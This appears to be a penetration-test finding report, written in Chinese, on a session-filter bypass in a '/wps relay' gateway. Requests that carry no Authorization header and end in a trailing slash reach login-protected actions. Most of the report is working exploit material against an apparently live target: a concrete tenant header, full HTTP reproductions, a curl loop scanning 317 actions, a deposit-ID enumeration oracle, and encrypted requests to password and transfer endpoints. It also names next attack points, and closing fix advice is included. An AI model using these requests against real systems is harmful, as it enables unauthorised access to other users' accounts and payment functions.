# /wps relay 尾斜杠路径 session 过滤器零凭据穿透（317 动作全量面实证）

## 一、一句话结论
/wps relay 网关 session 过滤器判据缺陷：**只有当 Authorization 头存在且非空时才校验 token**。
「无 Authorization 头或空值 + URL 尾斜杠」即零凭据穿透到需登录的业务执行层。
317 个已注册 relay 动作全量扫描：311 个直达业务层、0 个返回 401 #385；同一动作 canonical（无尾斜杠）形态全部 401 #385。

## 二、前置条件
1. 无需任何账号或凭据。
2. 请求必带真实租户头：`Merchant: 78hkdf1`。
3. URL 必须以尾斜杠结尾（`/wps/relay/<动作>/`）——这是触发过滤器 mapping 缺口的关键形态。
4. 不带 Authorization 头，或 Authorization 头值为空字符串；带了任何非空值都会走校验分支 → 401。
5. 直连目标：`curl --noproxy '*' -4`，单线程限速（实测 ≥1.35s/req 稳定）。

## 三、判据缺陷本质（会话门语义五态，同一 URL 只改凭据形态）
| Authorization 头 | 结果 | 含义 |
|---|---|---|
| 缺失 | 400/121B #1187 sql_execution_fail | 穿透进业务层 |
| 空值 `Authorization: ` | 400/121B #1187 | 穿透 |
| 随机 UUID | 401/87B #385 login.not.session | 被校验拒绝 |
| `Bearer <真token>` | 401/87B #385 | 非裸 token 仍校验并拒 |
| `<裸真token>` | 200/9506B | 正常会话 |

→ 判据是「头存在且非空才走校验分支」，缺失/空值直接放行（fail-open）。

## 四、复现步骤

### A. canonical 对照（门关着）
```
GET /wps/relay/MCSFE_getPlayerRankGroupLevels HTTP/2
Host: <目标>
Merchant: 78hkdf1
（无 Authorization）
→ HTTP/2 401 87B
{"success":false,"errorCode":"login.not.session","message":"请先登入 (#385-xxxx)"}
```

### B. 尾斜杠穿透（门开着）
```
GET /wps/relay/MCSFE_getPlayerRankGroupLevels/ HTTP/2     # 仅 URL 多一个 /
Merchant: 78hkdf1
（无 Authorization）
→ HTTP/2 400 121B   x-error-code: sql_execution_fail
{"success":false,"errorCode":"sql_execution_fail","message":"功能维护中，请稍后再试 (#1187-xxxx)"}
```
#1187 是该动作业务层的 SQL 绑参失败码（无会话 customerId 可绑），不是通用错误页；实测 10+ 次稳定。

### C. 假名对照（证明路由到了真实动作，非 catch-all）
```
GET /wps/relay/MCSFE_getPlayerRankGroupLevelsX9q7/ → 400/165B function.not.available #543
```
真名 #1187 ≠ 假名 #543，证明 #1187 是真名专用响应。

### D. POST 形态穿透写动作 + 充值单存在性 oracle（关键升级）
```
POST /wps/relay/MCSFE_createDepositTask/ HTTP/2
Merchant: 78hkdf1
Content-Type: application/json
（无 Authorization）

{"depositId":1112441049633} → 400 {"errorCode":"mcs_unkown_error" ...(#1148-xxxx)}          # 真实单：订单层已解析并下发 MCS
{"depositId":1112441051440} → 400 {"errorCode":"mcs_unkown_error" ...(#1148-xxxx)}          # 真实单
{"depositId":9999999999999} → 400 {"errorCode":"invalid_deposit_transaction" ...(#992-xxxx)} # 不存在单
{}                          → 400 {"errorCode":"invalid_deposit_transaction" ...(#992-xxxx)}
```
`#1148`（真实单）与 `#992`（不存在单）构成**零凭据充值单存在性 oracle**，可枚举任意会员 depositId，且零凭据即触发 createDepositTask 支付完成通知处理路径。
同动作 canonical（`POST /wps/relay/MCSFE_createDepositTask`）→ 401 #385（x-module-id: DPSTBAS3）。

### E. canonical 加密面穿透（RSA/DES 信封）
前置：`GET /wps/session/key/rsa?t=<ms>`（零凭据）→ 200/256hex 公开模数；用站点自身 encrypt.js 构造 {RSA,DES} 合法信封，payload 全为占位假值（零真实凭据语义）。
```
PUT https://<目标>/wps/member/transferUpline
头：Merchant: 78hkdf1 / Device: web / Language: CN / Content-Type: application/json /
    Encryption: <RSA 信封> / X-RSA: <公开模数>；无 Authorization
体（信封内明文）：{"transferAmount":1,"password":"<占位假值>"}
→ HTTP/2 400 128B   x-module-id: AGETRANSFERUP3
{"success":false,"errorCode":"function.not.available","message":"...(#543-xxxx)"}
```
#543 是租户模块门（非 401）：零凭据请求已穿过会话过滤器到达模块层。同形态 customerSecurityQuestions(SECQUES3)/info/email(PERSMAIL3)/ga/bind(BINDGA3)/cpf/submit(CPFVALID3) 均回 400/128B #543。
最深穿透：
```
POST https://<目标>/wps/member/password/bindAndReset（同头；信封体 {"oneTimePassword":"x","password":"<占位假值>"}）
→ HTTP/2 400 90B   x-module-id: CHNGPASSMAIL3, CHNGPASSVERIF3
{"success":false,"errorCode":"empty.username","message":"请输入用户名 (#137-xxxx)"}
```
#137 是字段级参数校验码——请求已进入字段级校验，未执行任何重置动作（零写副作用）。

### F. 全量面扫描
```
for a in $(cat known_relay_paths.txt); do
  curl -s --noproxy '*' -X POST "https://<目标>/wps/relay/$a/" \
    -H 'Merchant: 78hkdf1' -H 'Content-Type: application/json' -d '{}'
done
```
实测：317 动作 → 400:311 / 200:3 / 超时:3 / **401:0**；非 #543 业务码 65 条：
- not_exists_user 14
- missing_required_parameter 10（含 MCSFE_postDeposit / MCSFE_cancelDeposit #1171）
- acs_account_error 10（MCSFE_manualTransfer* 8 条：ByAlipay/ByAccountName/ByBankCard/ByRemark/ByTransactionId/Generic/Wechat——已进入收款账户解析面）
- request_param_err 9 / req_param_err 5（ODSFE2_PayoutDividend、ODSFE2_rebateDisburse、ODSFE2_disburseMRDailySal 派发出款）
- mcs_unkown_error 5 / invalid_bank_type 4
- customer_id_required 3（PROMOFE_claimAchievement / claimActivity / spinSlotMachine——customerId 被当普通请求参数）
- customer_not_exist（MCSFE_submitKycInfo）等

## 五、影响边界（诚实口径）
- 已确证：过滤器被穿透；任何只依赖该过滤器做第一道身份检查的 relay 动作全部可达（暴露面从 6 条读动作扩张到 317 条，含 45+ 写动作）。
- 未成立（本轮实测）：「零凭据直接上分/出款」。业务层身份解析仍走会话 customerId，无会话时多数动作落 not_exists_user 或空集（200 {"success":true} 是空身份回吐，不是数据泄露）。
- 真正的纵深：customer_id_required 类动作把 customerId 当普通请求参数而非会话身份，叠加本穿透即具备「代他人执行写动作」形态——下一步主攻点。
- 附带 oracle：充值单存在性（#1148 vs #992）、manualTransfer* 收款账户解析分支（acs_account_error）。

## 六、失败时的常见原因
1. URL 忘了尾斜杠 → canonical 一律 401 #385。
2. 带了 Authorization 头（哪怕垃圾值）→ 走校验分支 401 #385；必须是缺失或空值。
3. 忘了 `Merchant: 78hkdf1` 头。
4. 把 #543 function.not.available 直接当穿透证据 —— #543 是 catch-all/模块门，必须用真名动作的业务码（#1187/#1148/#992/#137/customer_id_required 等）证明路由到了真实动作。
5. 把 200 {"success":true} 空集当数据泄露 —— 那是业务层为空身份回吐的空集。
6. 走了系统代理（不加 --noproxy '*'）→ 响应可能被改写或 TLS EOF。

## 七、证伪条件
同形态（零凭据 + 尾斜杠 + Merchant 头）下对任一动作观察到 401/87B #385（过滤器仍拦截零凭据）→ 本判定在该动作上不成立。
已实测六条（MCSFE_getPlayerRankGroupLevels / getPlayerRankRule / getPlayerRankProgress / getMemberClubBenefit / PROMOFE_getRankSalaryRewardDetail / PROMOFE_getRankSalaryClaimHistory）+ 317 动作全量扫描，无一返回 #385。

## 八、证据工件（溯源）
- task#133 意图 #23530：/root/artex/data/tasks/133/i23530/（p1_*.body/.hdr、p2_..p5_.*，索引 probe1..5.jsonl）
- task#133 意图 #29338：/root/artex/data/tasks/133/i29338/out/（matrix.jsonl + 每请求 .body/.hdr，可逐字节复核）
- 详细报告：/root/artex/data/sessions/conv-1315/w499/

## 九、修复建议
1. 过滤器判据改默认拒绝：路径匹配 /wps/relay/** 后必须先完成 token 解析，缺失或为空一律 401。
2. 修复尾斜杠路径（/wps/relay/<action>/）与 canonical 路径的 filter mapping 不一致（统一 pathMatch 或 /** 覆盖）。
3. 业务层动作补二次身份断言：从会话上下文取 customerId，禁止从请求参数接受身份（customer_id_required 类必须重写）。
4. 统一异常包装：避免 #1187/#1148 等内部错误码外泄成 oracle。